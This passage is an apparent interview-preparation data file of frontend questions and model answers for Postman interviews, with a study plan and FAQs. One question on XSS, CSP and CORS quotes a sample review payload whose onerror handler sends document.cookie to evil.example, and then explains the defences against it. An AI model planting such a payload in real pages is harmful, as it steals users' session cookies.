        resourceLabel: 'A loop or recursion: which one for a tree? (free)',
        resourcePath: '/javascript/trivia/js-iteration-vs-recursion',
      },
      {
        id: 'one-post-two-screens',
        title: 'A feed and a post on two screens',
        statement:
          'Take a network for people who watch birds. The feed shows posts with a photo, a number of likes and a number of comments. The second screen shows one post with all its comments. Plan both.',
        whatThisMeasures: 'Do the two screens share their data, and do you know what the browser needs from the server?',
        clarifyFirst: [
          'Is the newest post at the top, or does the server choose the order?',
          'Should new posts appear while somebody reads?',
          'Do people use this mostly on a phone, with a slow connection?',
        ],
        strongAnswer: [
          'Store each post once, under its id. The feed is only a list of ids:\n```\n' +
            'const state = {\n' +
            '  posts: {\n' +
            '    p7: {\n' +
            "      id: 'p7', text: 'An owl!',\n" +
            '      likes: 4, likedByMe: true,\n' +
            '    },\n' +
            '  },\n' +
            "  feed: ['p7'],\n" +
            "  next: 'c_81',\n" +
            '};\n```\nAfter a click on a post, the second screen can show at once what the browser already has. Only the comments need time.',
          'Load the feed in parts, with a cursor: a mark that says where the next part begins. One request and its response:\n```\n' +
            'GET /feed?after=c_81\n' +
            '\n' +
            '{\n' +
            '  "posts": [{\n' +
            '    "id": "p8", "text": "A heron",\n' +
            '    "likes": 2, "likedByMe": false,\n' +
            '    "photo": {\n' +
            '      "url": "/8.jpg", "alt": "…",\n' +
            '      "width": 900, "height": 600\n' +
            '    }\n' +
            '  }],\n' +
            '  "next": "c_96"\n' +
            '}\n```\nWith page numbers, three new posts push three old ones onto the next page, and the user sees them twice. If a part fails to load, keep the posts that are there, and show the error with a button "Try again" at the end of the list.',
          'A like changes the number and `likedByMe` at once. After two quick taps, the responses can arrive in the wrong order. Send one request at a time for each post, and remember only the last wish. If a request fails, go back to the last state that the server confirmed, and tell the user.',
          'Do not push new posts in at the top while somebody reads. Show a button instead: "3 new posts".',
          'The width and height of the photo come with the post, so the text does not jump when the photo arrives. Photos below the first screen get `loading="lazy"`.',
          'For a screen reader, each photo needs an `alt` text, and the like is a `button` with `aria-pressed`.',
          'When the user comes back from a post, the feed should stand where it was. For this, keep the loaded posts and the scroll position when the screen changes. After some hundred posts, render only those near the view (question 16).',
          'In the backend, a second request returns one post with its comments. For a feed in order of time, the cursor holds the time and the id of the last post, because two posts can have the same time. If the server ranks the posts, it must keep the order for this visit, or the user can miss a post.',
        ],
        commonMiss:
          'Two copies of a post, one for the feed and one for its own screen. After a like on one screen, the other one still shows the old number.',
        resourceLabel: 'How a cache keeps one copy of each object (free)',
        resourcePath: '/javascript/trivia/js-graphql-client-cache-normalization',
      },
      {
        id: 'a-page-is-a-list-of-blocks',
        title: 'A wiki page with images',
        statement:
          'A mountain club has one page for each of its huts. Members write text, add photos and save. Everybody else only reads. Plan the frontend.',
        whatThisMeasures: 'Can your data hold text and photos in any order, and does the user see what happens during a save?',
        clarifyFirst: [
          'Can two members edit the same page at the same time?',
          'What does the text need: headings, links, tables?',
          'How large can a photo be?',
        ],
        strongAnswer: [
          'A page is a list of blocks, and each block has an id and a type. A text is a list of parts, because a word in the middle can be bold or a link:\n```\n' +
            'const hut = {\n' +
            '  version: 12,\n' +
            '  blocks: [\n' +
            '    { id: \'b1\', type: \'text\', parts: [\n' +
            '      { text: \'The spring is dry. See the \' },\n' +
            '      { text: \'map\', link: \'/huts/3/map\' },\n' +
            '    ] },\n' +
            '    {\n' +
            '      id: \'b2\', type: \'image\',\n' +
            '      url: \'/p/31.jpg\', alt: \'Hut in snow\',\n' +
            '    },\n' +
            '  ],\n' +
            '};\n```',
          'Put text onto the page as text, without `innerHTML`. Check each link, because a `javascript:` address runs code:\n```\n' +
            'const base = \'https://huts.example\';\n' +
            'const safe = [\'http:\', \'https:\', \'mailto:\'];\n' +
            '\n' +
            'function isSafe(link) {\n' +
            '  try {\n' +
            '    const url = new URL(link, base);\n' +
            '    return safe.includes(url.protocol);\n' +
            '  } catch {\n' +
            '    return false;\n' +
            '  }\n' +
            '}\n```\nWithout `base`, `/huts/3/map` counts as unsafe.',
          'Readers get the page without the editor. This makes the download smaller, and the server can send finished HTML.',
          'The upload begins when a photo is chosen. Until it is done, the block shows the file from the device, with `URL.createObjectURL`. This `blob:` address dies with the open page, so it must not be saved. Give the block the state "uploading", and leave it out of each save until the server has sent the real address. Then save again, and call `URL.revokeObjectURL`.',
          'Save two seconds after the last key, but wait 15 seconds at most if somebody types without a pause. Keep a copy in the browser too, because the tab can be closed before the save. Show one of three words: saving, saved, or not saved.',
          'Send `version` with each save, and take the new one from the response. Wait for this response before you send what has changed since. If another member has saved in between, the server answers 409. Then keep the text of this member, and show both versions side by side.',
          'For live editing, each change goes to all open pages, and a library such as Yjs merges them.',
        ],
        commonMiss:
          'Remembering the place of a block during an upload. While the photo is on its way, the member adds a text above it, and `blocks[1]` is now another block. Look for the block by its id.',
        resourceLabel: 'When a late answer changes the wrong thing (free)',
        resourcePath: '/javascript/trivia/js-async-race-conditions',
      },
      {
        id: 'both-versions-for-a-while',
        title: 'A major upgrade: support both versions for a while',
        statement:
          'One repository holds four apps and a package `ui` with the components that they share. All of them use React 18. Bring them to React 19 while four teams go on with their work.',
        whatThisMeasures: 'Can you cut one large change into small ones, so that each can go live and be taken back?',
        clarifyFirst: [
          'Can each app go live on its own?',
          'Who may change `ui`, and how long does a review take?',
          'Is there a date on which the old version must be gone?',
        ],
        strongAnswer: [
          'First find out who uses what. `npm ls react` lists each installed version, and the package that asks for it. Look also for libraries whose own peer range ends at 18, because they decide when you can begin.',
          'Read the list of breaking changes, and search your code for each of them. Repair what also works in the old version, and let it go live now. React 18.3 helps, because it warns about things that 19 removes.',
          'Then let `ui` work with both versions. A peer dependency says that the app brings its own React:\n```\n' +
            '"peerDependencies": {\n' +
            '  "react": "^18.3.0 || ^19.0.0",\n' +
            '  "react-dom": "^18.3.0 || ^19.0.0"\n' +
            '}\n```\nRun the tests of `ui` in two CI jobs, one with 18 and one with 19.',
          'Inside one repository, this is not enough. `ui` is only a link, and the bundler looks for `react` from the real folder of `ui`. Tell the bundler of each app to take the app\'s own copy:\n```\n' +
            '// vite.config.js of each app\n' +
            'export default {\n' +
            '  resolve: {\n' +
            '    dedupe: [\'react\', \'react-dom\'],\n' +
            '  },\n' +
            '};\n```\nThis repairs only the bundle. Jest needs the same rule in `moduleNameMapper`, and two versions of `@types/react` can give type errors where an app uses `ui`.',
          'After that, move one app at a time, the smallest first. Each move is one pull request, so the way back is one revert. If all four teams agree on one day, a single pull request can move all apps instead.',
          'At the end, remove the support for the old version. Give this step an owner and a deadline, or both versions stay for years.',
        ],
        commonMiss:
          'Trusting the peer range alone. We tried it with npm workspaces and Vite. After one app had moved to 19, the shared button in it still got React 18 and failed with "Cannot read properties of null (reading \'useState\')". With `dedupe`, both apps worked.',
        resourceLabel: 'What ^ means, and what the lockfile does (free)',
        resourcePath: '/javascript/trivia/js-npm-versions-and-lockfile',
      },
      {
        id: 'a-promise-in-four-steps',
        title: 'A Promise in four steps',
        statement:
          'Our example: a parcel service writes its own small Promise. `new Parcel((resolve, reject) => …)` stands for a parcel on its way. Write `then` and `catch`, so that `parcel.then(weigh).then(print)` works.',
        whatThisMeasures: 'Can you write what one `then` hands over to the next, and can you say it in your own words?',
        clarifyFirst: [
          'May a callback return another Promise?',
          'Do you want `finally` too?',
          'Shall I write the good case first and add errors later?',
        ],
        strongAnswer: [
          'Step 1, pending: the parcel is still on its way, and `then` stores its callback in a list.',
          'Step 2, fulfilled: the parcel is there. `then` still calls back, but as a microtask, so after the current code.',
          'Step 3, rejected: the parcel is lost. A parcel settles only once. If a callback throws an error, the next parcel is rejected.',
          'Step 4, the chain: each `then` returns a new Parcel, and its value is what the callback returned.\n```\n' +
            'class Parcel {\n' +
            '  state = \'pending\';\n' +
            '  waiting = [];\n' +
            '\n' +
            '  constructor(run) {\n' +
            '    const settle = (state) => (value) => {\n' +
            '      if (this.state !== \'pending\') return;\n' +
            '      this.state = state;\n' +
            '      this.value = value;\n' +
            '      this.waiting.forEach((call) => call());\n' +
            '    };\n' +
            '    const resolve = settle(\'fulfilled\');\n' +
            '    const reject = settle(\'rejected\');\n' +
            '    try {\n' +
            '      run(resolve, reject);\n' +
            '    } catch (error) {\n' +
            '      reject(error);\n' +
            '    }\n' +
            '  }\n' +
            '\n' +
            '  then(onFulfilled, onRejected) {\n' +
            '    return new Parcel((resolve, reject) => {\n' +
            '      const answer = () => {\n' +
            '        const good = this.state === \'fulfilled\';\n' +
            '        const use = good\n' +
            '          ? onFulfilled\n' +
            '          : onRejected;\n' +
            '        if (typeof use !== \'function\') {\n' +
            '          return good\n' +
            '            ? resolve(this.value)\n' +
            '            : reject(this.value);\n' +
            '        }\n' +
            '        try {\n' +
            '          const next = use(this.value);\n' +
            '          if (typeof next?.then === \'function\') {\n' +
            '            next.then(resolve, reject);\n' +
            '          } else {\n' +
            '            resolve(next);\n' +
            '          }\n' +
            '        } catch (error) {\n' +
            '          reject(error);\n' +
            '        }\n' +
            '      };\n' +
            '      const call = () => queueMicrotask(answer);\n' +
            '      if (this.state === \'pending\') {\n' +
            '        this.waiting.push(call);\n' +
            '      } else {\n' +
            '        call();\n' +
            '      }\n' +
            '    });\n' +
            '  }\n' +
            '\n' +
            '  catch(onRejected) {\n' +
            '    return this.then(undefined, onRejected);\n' +
            '  }\n' +
            '}\n```',
          "Try it with a rejected parcel and `.catch(() => 'a new one').then(print)`. It prints \"a new one\", because a `catch` that returns a value repairs the chain.",
          'The test for `next.then` makes the code wait for each object with a `then` method. Say what is missing. A real one also waits when `resolve` itself gets a Promise, and it reports an error that nobody catches.',
        ],
        commonMiss:
          'A `then` that returns `this`. After `const kilos = parcel.then(weigh)`, both names stand for the same object. So `kilos.then(print)` prints the parcel instead of its weight.',
        resourceLabel: 'Promise chains and async/await (free)',
        resourcePath: '/javascript/trivia/js-promises-async-await',
      },
      {
        id: 'order-limit-first-error',
        title: 'An async map with a limit',
        statement:
          'A library looks up the titles of books, and `getTitle(id)` returns a Promise. Write `titlesFor(ids, getTitle, limit)`. It returns the titles in the order of the ids, and it makes only `limit` calls at a time.',
        whatThisMeasures: 'Do you know which calls run at the same time, and what one failed call does to the others?',
        clarifyFirst: [
          'May all calls run at once, or is there a limit?',
          'Do you want to stop at the first error, or get all other results?',
          'Is the order of the results important?',
        ],
        strongAnswer: [
          'Without a limit, it is one line: `Promise.all(ids.map((id) => getTitle(id)))`. The results have the order of `ids`, no matter which call comes back first.',
          'With a limit, start some workers. Each one takes the next item until none is left. The general function:\n```\n' +
            'async function inParallel(\n' +
            '  list, fn, limit = Infinity,\n' +
            ') {\n' +
            '  const out = [];\n' +
            '  let next = 0;\n' +
            '  async function worker() {\n' +
            '    while (next < list.length) {\n' +
            '      const i = next++;\n' +
            '      out[i] = await fn(list[i]);\n' +
            '    }\n' +
            '  }\n' +
            '  const count = Math.min(limit, list.length);\n' +
            '  await Promise.all(\n' +
            '    Array.from({ length: count }, worker),\n' +
            '  );\n' +
            '  return out;\n' +
            '}\n```\nThrow an error for a limit below 1. Otherwise, no worker starts, and the result is an empty list.',
          'Two workers never take the same item. There is no `await` between the test and `next++`, and JavaScript runs one piece of code at a time.',
          'After the first error, `Promise.all` rejects at once, but the other workers go on and start new calls. To stop them, catch the error in the worker, set `next = list.length`, and throw it again.',
          'If you want all the other results, store `{ ok: false, error }` for the failed call and go on.',
        ],
        commonMiss:
          '`out.push(await fn(list[i]))` instead of `out[i]`. If three calls take 30, 10 and 20 milliseconds, the results come in the order 2, 3, 1.',
        resourceLabel: 'The event loop, step by step (free)',
        resourcePath: '/javascript/trivia/js-event-loop',
      },
      {
        id: 'ask-class-list',
        title: 'Elements by class name in plain JavaScript',
        statement:
          "The page of a cinema has one element for each seat, with classes such as `seat`, `free` and `wide`. Write `byClass(root, 'free seat')`. It returns all elements inside `root` that have both classes.",
        whatThisMeasures: 'Do you compare whole class names, or do you only search for a piece of text?',
        clarifyFirst: [
          'Can I get two class names in one string?',
          'Does `root` itself count?',
          'Should the result change when the page changes?',
        ],
        strongAnswer: [
          'Split the names, then walk through the tree:\n```\n' +
            'function byClass(root, names) {\n' +
            '  const wanted = names\n' +
            '    .split(/\\s+/)\n' +
            '    .filter(Boolean);\n' +
            '  const found = [];\n' +
            '  const walk = (el) => {\n' +
            '    for (const child of el.children) {\n' +
            '      const has = (name) =>\n' +
            '        child.classList.contains(name);\n' +
            '      if (wanted.every(has)) found.push(child);\n' +
            '      walk(child);\n' +
            '    }\n' +
            '  };\n' +
            '  if (wanted.length > 0) walk(root);\n' +
            '  return found;\n' +
            '}\n```',
          'Use `children`, because it holds only elements. `childNodes` also holds text, and text has no `classList`.',
          'Why the test for `wanted.length`? `every` returns true for an empty list, so a string of spaces would find each element.',
          'The real method returns a live collection, which changes together with the page. If four elements have the class, `for (const el of live) el.remove()` leaves two of them, because the collection gets shorter while the loop counts on.',
        ],
        commonMiss:
          "`el.className.includes('free')`. It also finds a seat with the class `free-soon`. And on an `svg` element, `className` is an object, so this call throws an error.",
        resourceLabel: 'What the DOM is (free)',
        resourcePath: '/html/trivia/html-dom',
      },
      {
        id: 'one-attack-three-words',
        title: 'XSS, CSP and CORS: follow one attack',
        statement:
          'Our example: a shop for plants shows reviews. Somebody writes this one: `<img src="x" onerror="fetch(\'https://evil.example/?c=\' + document.cookie)">`. The page puts it into `innerHTML`. What happens, and what stops it?',
        whatThisMeasures: 'Three jobs that people mix up: which one is the attack, which one protects you, and which one does something else?',
        clarifyFirst: [
          'Do reviews need any HTML, for example bold text?',
          'Which cookies can a script read on this site?',
          'Can we change the headers that the server sends?',
        ],
        strongAnswer: [
          'XSS (cross-site scripting) is the attack. The picture does not exist, so `onerror` runs: code of a stranger, with the rights of your user.',
          'Close the hole first. Put the review onto the page as text, with `textContent` or as a normal value in React. If reviews need HTML, clean it with a library such as DOMPurify.',
          "CSP (Content Security Policy) is the second wall. It is a header with a list of what the page may run and load. With `script-src 'self'`, the browser does not run the code in `onerror`. `connect-src 'self'` stops only this `fetch`: the cookie could still leave in the address of an image.",
          "The drawback of `script-src 'self'`: it also blocks your own scripts that stand inside the HTML. They need a nonce (a random value for each response) or a hash. Begin with `Content-Security-Policy-Report-Only`, which only reports what the real header would block.",
          'CORS has another job. With it, a server allows scripts of another origin (another scheme, host or port) to read its responses. Before a POST with JSON, the browser first asks with `OPTIONS`. Without a yes from the server, it does not send the POST.',
          'Set `HttpOnly` on the cookie of the session, and `document.cookie` does not contain it any more. But foreign code could still send requests in the name of the user.',
          'Say it in three sentences: "XSS is foreign code in my page. CSP limits what this code can do. CORS lets another origin read the responses of my server."',
        ],
        commonMiss:
          '"CORS stops the attack, because evil.example is another origin." We ran it in Chromium with two local servers. The console showed a CORS error, but the cookie had already arrived. CORS keeps the script from reading the response. It does not keep the browser from sending this request.',
        resourceLabel: 'What CORS allows, and how to set it (free)',
        resourcePath: '/javascript/trivia/js-secure-cors-handling',
      },
      {
        id: 'measure-then-a-window',
        title: 'A very long list: measure, then render a part',
        statement:
          'A lost-property office has a list of 5,000 items. Each row is 40 pixels high, and the list shows 600 pixels. There is a filter field above it, and typing in it feels slow.',
        whatThisMeasures: 'Do you look for the slow part first, and do you know what you lose with the usual repair?',
        clarifyFirst: [
          'Do all rows have the same height?',
          'Do people search in the page with Ctrl+F?',
          'Does a row keep something itself, such as a tick?',
        ],
        strongAnswer: [
          'Measure first. Record one key press in the Performance panel of the browser. It shows whether the time goes to your components or to the layout.',
          'Try the small steps. Pass the filter text through `useDeferredValue`, and put the list into `memo`. Only the two together keep the field quick, because the list then renders later. In CSS, `content-visibility: auto` lets the browser skip the layout of rows outside the view, and a search in the page still finds them. Give the rows a fixed `height` too, or the scrollbar is wrong.',
          'If that is not enough, render only the rows in view. This is called virtualisation, or windowing:\n```\n' +
            'const height = 40;\n' +
            'const top = Math.floor(scrollTop / height);\n' +
            'const first = Math.max(0, top - 5);\n' +
            'const last = Math.min(rows.length, top + 21);\n' +
            'const shown = rows.slice(first, last);\n```\n15 rows fit, and one more can be half in view. Five extra rows on each side hide the gaps while the user scrolls.',
          'Around the rows, put a box with `position: relative` and the full height, here 200,000 pixels. This keeps the scrollbar right. Each row has `position: absolute` and `top: 0`, and `translateY` moves it down to its place: the row with index 100 by 4,000 pixels.',
          'Say what you lose. Ctrl+F finds only the rows that are rendered. If the row with the focus leaves the window, the focus is gone. A screen reader reports a short list, so give it the real numbers with `aria-setsize` and `aria-posinset`.',
          'Ask whether anybody wants to read 5,000 items. Pages, or a better filter on the server, can be the simpler answer.',
        ],
        commonMiss:
          '`key={i}` for the rows in view, where `i` is the place in the window. After a scroll, a tick in the third row marks another item. With the id as `key`, it marks the right one, but it is lost when the row leaves the view. Keep the ticks outside the rows, as a `Set` of ids.',
        resourceLabel: 'What keys do in a list (free)',
        resourcePath: '/react/trivia/react-keys-in-lists',
      },
      {
        id: 'one-listener-for-the-hall',
        title: 'Bubbling and delegation in a concert hall',
        statement:
          'The plan of a concert hall has 300 buttons, one for each seat, and each button holds a small `svg`. One listener on the plan should book the seat that somebody clicks.',
        whatThisMeasures: 'Do you know which element was clicked, and which element is listening?',
        clarifyFirst: [
          'Are seats added or removed while the page is open?',
          'Does something else on the page listen for clicks too?',
          'Must I support more than a click?',
        ],
        strongAnswer: [
          'A click first goes down from `window`, through the document, to the element that was hit (capturing). Then it goes back up through all its ancestors (bubbling).',
          'For this reason, a listener on the plan hears each click on a seat, also on a seat that was added later. This is delegation:\n```\n' +
            "plan.addEventListener('click', (event) => {\n" +
            '  const seat = event.target\n' +
            "    .closest('[data-seat]');\n" +
            '  if (seat) book(seat.dataset.seat);\n' +
            '});\n```',
          '`event.target` is the innermost element that was hit. `event.currentTarget` is the element whose listener runs now, here the plan.',
          'Not all events bubble. `focus` does not, so listen for `focusin` instead.',
          'Be careful with `stopPropagation` in a seat. The plan does not hear the click then, and neither does a menu that closes after a click somewhere else.',
        ],
        commonMiss:
          'Reading `event.target.dataset.seat`. At the edge of the button it works. But a click on the picture hits the `path` inside the `svg`. It has no `data-seat`, so the result is `undefined`.',
        resourceLabel: 'target and currentTarget, compared (free)',
        resourcePath: '/javascript/trivia/js-event-target-vs-currenttarget',
      },
      {
        id: 'ways-up-to-each-place',
        title: 'A string of digits: count the ways up to each place',
        statement:
          'A driver wrote down the bus lines of one evening without spaces: `7127`. The city has the lines 1, 2, 7, 12, 27 and 71. In how many ways can you read this note?',
        whatThisMeasures: 'Can you turn "try everything" into a table with one number for each place?',
        clarifyFirst: [
          'Which numbers are allowed: a list, or all numbers in a range?',
          'How long can the string be?',
          'Do you want the ways themselves, or only how many there are?',
        ],
        strongAnswer: [
          'Say the idea first. Look at the last number in the string. Everything before it is a shorter string, and we already know in how many ways that one can be cut.',
          'Fill the table from left to right. `up[end]` counts the ways for the first `end` digits, and `lines` is a Set of strings:\n```\n' +
            'function ways(text, lines, longest) {\n' +
            '  const up = [1n];\n' +
            '  for (let end = 1; end <= text.length; end++) {\n' +
            '    up[end] = 0n;\n' +
            '    const first = Math.max(0, end - longest);\n' +
            '    for (let from = first; from < end; from++) {\n' +
            '      const piece = text.slice(from, end);\n' +
            '      if (lines.has(piece)) {\n' +
            '        up[end] += up[from];\n' +
            '      }\n' +
            '    }\n' +
            '  }\n' +
            '  return up[text.length];\n' +
            '}\n```',
          '`up[0]` is 1, because there is one way to read an empty string. The `n` makes it a `BigInt`. With normal numbers, a long note gives a wrong count.',
          'For `7127`, the table is 1, 1, 2, 3, 5. The five ways are 7 1 2 7, 71 2 7, 7 12 7, 7 1 27 and 71 27.',
          '`longest` is the number of digits in the longest line, here 2. A note with 1,000 digits then needs about 2,000 steps.',
          'If the interviewer gives you a range instead of a list, only the test in the middle changes. Compare `Number(piece)` with the smallest and the largest number, and ask what a 0 at the front means.',
        ],
        commonMiss:
          "Turning each piece into a number before you look it up. Take the note `107` and the lines 1, 7 and 10. There is one way to read it: 10 and 7. But `Number('07')` is 7, so your code also counts 1 and 07.",
        resourceLabel: 'Algorithms for frontend interviews (free guide)',
        resourcePath: '/guides/interview-blueprint/dsa-for-fe',
      },
    ],
  },
  prepPlan: {
    kicker: 'Actionable preparation',
    title: 'A 7-day Postman frontend interview preparation plan',
    intro: 'Tasks marked with (Premium) and all locked questions need Premium.',
    days: [
      {
        day: 'Day 1',
        focus:
          'The file explorer: read the answer guide of question 1, then close it. Build it with the plan for 60 minutes. In the evening, add the move, and explain it aloud.',
        artifact: 'A file explorer with a rename and a move.',
        practice: [
          { label: 'Turn a flat list into a tree', path: '/javascript/coding/js-build-tree-from-flat-list' },
          { label: 'A file explorer that also works with the keyboard (Premium)', path: '/react/coding/react-file-explorer' },
        ],
      },
      {
        day: 'Day 2',
        focus:
          'A small build in the talk with a manager: tell the story of one project in two minutes. Then build a stopwatch against the clock. After that, say the short answers to questions 17 and 19 to 22 aloud, and then the five follow-up questions.',
        artifact: 'A stopwatch that survives a double click, and a recording of your answers.',
        practice: [
          { label: 'A stopwatch with laps', path: '/react/coding/react-stopwatch-with-laps' },
          { label: 'What belongs in a ref, and what in state', path: '/react/trivia/react-useref-vs-usestate' },
          { label: 'A timer that counts down (Premium)', path: '/react/coding/react-countdown-timer' },
        ],
      },
      {
        day: 'Day 3',
        focus:
          'A form that people build themselves: write the form builder of question 2 in one sitting.',
        artifact: 'A form with three types of fields, and a type that you can change without keeping an old answer.',
        practice: [
          { label: 'Controlled and uncontrolled inputs', path: '/react/trivia/react-controlled-vs-uncontrolled' },
          { label: 'A form builder: add fields, change their order, see the form (Premium)', path: '/react/coding/react-form-builder' },
          { label: 'A form from a description: render it, check it, submit it (Premium)', path: '/react/coding/react-schema-form-submit' },
        ],
      },
      {
        day: 'Day 4',
        focus:
          'Design with a clock: plan the social feed (question 6) with our plan for 45 minutes. In the afternoon, take the wiki page or the team chat (7 or 8), and use AI only for the list of things that can fail.',
        artifact: 'Two plans on paper, each with two trade-offs.',
        practice: [
          { label: 'Plan a list that loads more while you scroll', path: '/system-design/infinite-scroll-list' },
          { label: 'Plan a help centre with a few writers and many readers', path: '/system-design/help-center-publishing' },
          { label: 'Plan a news feed with live updates (Premium)', path: '/system-design/news-feed-timeline' },
          { label: 'Plan an inbox for messages, close to question 8 (Premium)', path: '/system-design/messaging-inbox-frontend' },
        ],
      },
      {
        day: 'Day 5',
        focus:
          'JavaScript without a library: write the Promise of question 11 and the async map of question 12. Say for each line what breaks without it. Then make a nested array flat in ten minutes.',
        artifact: 'Three functions that you can write again from an empty file.',
        practice: [
          { label: 'A Promise that you settle from outside', path: '/javascript/coding/js-create-deferred-promise' },
          { label: 'Make an array one level flatter', path: '/javascript/coding/js-flatten-once' },
          { label: 'The whole Promise: then, catch and finally (Premium)', path: '/javascript/coding/js-promise-polyfill' },
          { label: 'An async map with a limit (Premium)', path: '/javascript/coding/js-concurrency-map-limit' },
        ],
      },
      {
        day: 'Day 6',
        focus:
          'The browser, and one algorithm: go through XSS, CSP and CORS (question 15) with one attack, and through bubbling (question 18) with one click. Then solve a task on a grid, and review why one CSS rule wins over another. For a senior job, take questions 9 and 10 on the monorepo instead of the grid.',
        artifact: 'Two drawings: the path of an attack, and the path of a click.',
        practice: [
          { label: 'What a Content Security Policy does, and what it does not', path: '/javascript/trivia/web-content-security-policy' },
          { label: 'Which CSS rule wins, and why', path: '/css/trivia/css-cascade-order' },
          { label: 'Small functions on grids: steps, groups and spread', path: '/javascript/coding/js-grid-steps-groups-and-spread' },
          { label: 'What a monorepo is, and how to structure one', path: '/javascript/trivia/web-monorepo' },
        ],
      },
      {
        day: 'Day 7',
        focus:
          'Your opinion, and the file explorer again: use Postman for half an hour and write down one feature in four sentences. Then build the file explorer once more, faster than on day 1.',
        artifact: 'One feature, two stories, and a file explorer that works by minute 45.',
        practice: [{ label: 'How to tell a story about your work', path: '/guides/behavioral/stories' }],
      },
    ],
  },
  faqs: {
    kicker: 'Preparation FAQ',
    title: 'Questions about the process and the job',
    items: [
      {
        question: 'How many interview rounds does Postman have for frontend engineers?',
        answer:
          'Three to five. A senior candidate had three in January 2025, and the candidate from May 2026 had four after the call with the recruiter. One account from July 2025 says five. Ask for your list in the first call.',
      },
      {
        question: 'How long does the interview process at Postman take?',
        answer:
          'Between six days and about five weeks. The six days were in Bengaluru in May 2026. Two processes in 2025 took two to three weeks, and the one in San Francisco in 2024 took about five weeks.',
      },
      {
        question: 'Can I use another framework than React in the machine coding round?',
        answer:
          'Ask your recruiter before the interview. Each account that names a framework names React, and nobody reports a build in Angular or Vue.',
      },
      {
        question: 'Can I use AI in a Postman interview?',
        answer:
          'It depends on the interview, so ask each time. AI was allowed in a frontend design interview in May 2026, and in a coding interview of a senior engineer in September 2026. No frontend account says anything about AI in the React build, so practise the build without AI first.',
      },
      {
        question: 'Is there a take-home assignment?',
        answer:
          'Probably not for a frontend job. The only frontend account that clearly has a take-home task is from 2020 or 2021. One team, Codegen, does begin with one, as the third table shows.',
      },
      {
        question: 'Does Postman ask algorithm questions in frontend interviews?',
        answer:
          'Sometimes. Two of the questions above are algorithms: one on a grid, for a senior job in 2024, and one on a string of digits, for a first-level job in 2022. The accounts from 2025 and 2026 name none.',
      },
      {
        question: 'What if the job is full stack?',
        answer:
          'Then ask how much of it is frontend. In 2024, a full-stack candidate talked mostly about the backend and built a service for short links in Node.js. The rejection said that the job needed more frontend than the candidate had done.',
      },
      {
        question: 'Does Postman hire frontend engineers at the moment?',
        answer:
          'In December 2026, a search showed two frontend jobs in Bengaluru and one in San Francisco. The two in Bengaluru ask for two to four years of experience, and the third one asks for six or more. We saw only the search results. All three name React, and two name TypeScript. Check on the careers page whether the jobs are still open.',
      },
    ],
  },
  resourceLinks: {
    kicker: 'Free public practice',
    title: 'What you can practise for free',
    intro: 'You can open these without Premium and without signing in.',
    items: [
      {
        label: 'Plan a file browser for very large shared folders',
        description: 'The next step after question 1: very many files, and people who move the same folder at the same time.',
        path: '/system-design/web-file-browser',
      },
      {
        label: 'What TypeScript adds, and when to use an interface or a type',
        description: 'The job adverts name it.',
        path: '/javascript/trivia/js-typescript-interface-vs-type',
      },
      {
        label: 'How to test a component that loads data',
        description: 'In a talk about your code, "How would you test this?" is an easy next question.',
        path: '/react/trivia/react-testing-loading-component',
      },
      {
        label: 'You take over an old frontend app: what do you do first?',
        description: 'Good preparation for a given app, and for the talk about a major upgrade.',
        path: '/javascript/trivia/web-take-over-legacy-app',
      },
    ],
  },
  methodNote: {
    kicker: 'Method',
    title: 'How this guide was made',
    paragraphs: [
      'We read public accounts from 2018 to 2026, and three pages of Postman itself.',
    ],
  },
  cta: {
    kicker: 'Full company practice',
    title: 'Continue with the full Postman practice set',
    copy:
      'Premium opens every locked question with its answer guide. It also opens the tasks behind them, such as the form builder and the news feed.',
    buttonLabel: 'Unlock the full Postman practice set',
    src: 'company_preview_postman',
  },
  about: [
    'Postman frontend interview preparation',
    'Postman machine coding round',
    'React and JavaScript questions in a Postman interview',
    'Frontend system design interview at Postman',
  ],
  indexAnchorLabel: 'Postman frontend interview questions',
};
